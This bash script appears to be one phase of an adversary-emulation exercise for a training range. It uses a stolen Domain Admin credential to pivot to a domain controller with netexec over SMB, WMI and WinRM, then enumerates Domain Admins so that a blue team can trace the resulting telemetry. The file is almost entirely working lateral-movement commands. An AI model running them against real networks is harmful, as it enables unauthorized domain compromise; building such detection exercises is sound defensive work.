#!/bin/bash
#
# Phase 6 - Lateral Movement (MITRE TA0008)
#
# Use the recovered christophe (Domain Admin) credential to pivot from srv01 to
# the domain controller dc01. Generates the Type-3/Type-10 DA logons and remote
# execution (WMI / WinRM) telemetry on the DC that the blue team should trace
# back to the stolen scheduled-task account.
#
# NOTE: this replaces the previous version of this script, which targeted a
# different lab entirely (dharma.local / jack / Kerberoasting). The deployed
# EISTI range has no kerberoastable SPN account; the DA path here is the
# LSASS-harvested christophe credential (see credential_access.sh).
#
# Env (from run.sh): DC_IP, DC_HOST, DOMAIN, DOMAIN_NB, OUT. DA cred from
# $OUT/da_cred (falls back to DA_USER/DA_PASS env).

source "$(dirname "${BASH_SOURCE[0]}")/lib.sh"

if [ -z "${DC_IP:-}" ]; then
    err "DC_IP not set (run via run.sh)"
    exit 1
fi

# Load the DA credential recovered in credential_access.
if [ -f "$OUT/da_cred" ]; then
    DA_USER="$(cut -d: -f1 "$OUT/da_cred")"
    DA_PASS="$(cut -d: -f2- "$OUT/da_cred")"
fi
DA_USER="${DA_USER:-christophe}"
DA_PASS="${DA_PASS:-}"
if [ -z "$DA_PASS" ]; then
    err "no Domain Admin credential available (run credential_access first)"
    exit 1
fi

log "pivoting to DC ${DC_HOST:-$DC_IP} as ${DOMAIN_NB:-$DOMAIN}\\${DA_USER}"

step "confirming DA access to the domain controller (netexec smb)"
run nxc smb "$DC_IP" -u "$DA_USER" -p "$DA_PASS" -d "$DOMAIN" \
    --shares | tee "$OUT/lat_dc_shares.txt"

step "remote command execution on the DC via WMI"
run nxc smb "$DC_IP" -u "$DA_USER" -p "$DA_PASS" -d "$DOMAIN" \
    --exec-method wmiexec -x "whoami & hostname & ipconfig" \
    | tee "$OUT/lat_dc_whoami.txt"

step "remote command execution on the DC via WinRM"
run nxc winrm "$DC_IP" -u "$DA_USER" -p "$DA_PASS" -d "$DOMAIN" \
    -x "whoami /groups" | tee "$OUT/lat_dc_winrm.txt"

step "enumerating domain admins / high-value targets from the DC"
# netexec moved --groups to the ldap protocol; smb --groups now errors out.
run nxc ldap "$DC_IP" -u "$DA_USER" -p "$DA_PASS" -d "$DOMAIN" \
    --groups "Domain Admins" | tee "$OUT/lat_domain_admins.txt"

log "lateral movement to DC complete; evidence under $OUT/lat_*.txt"
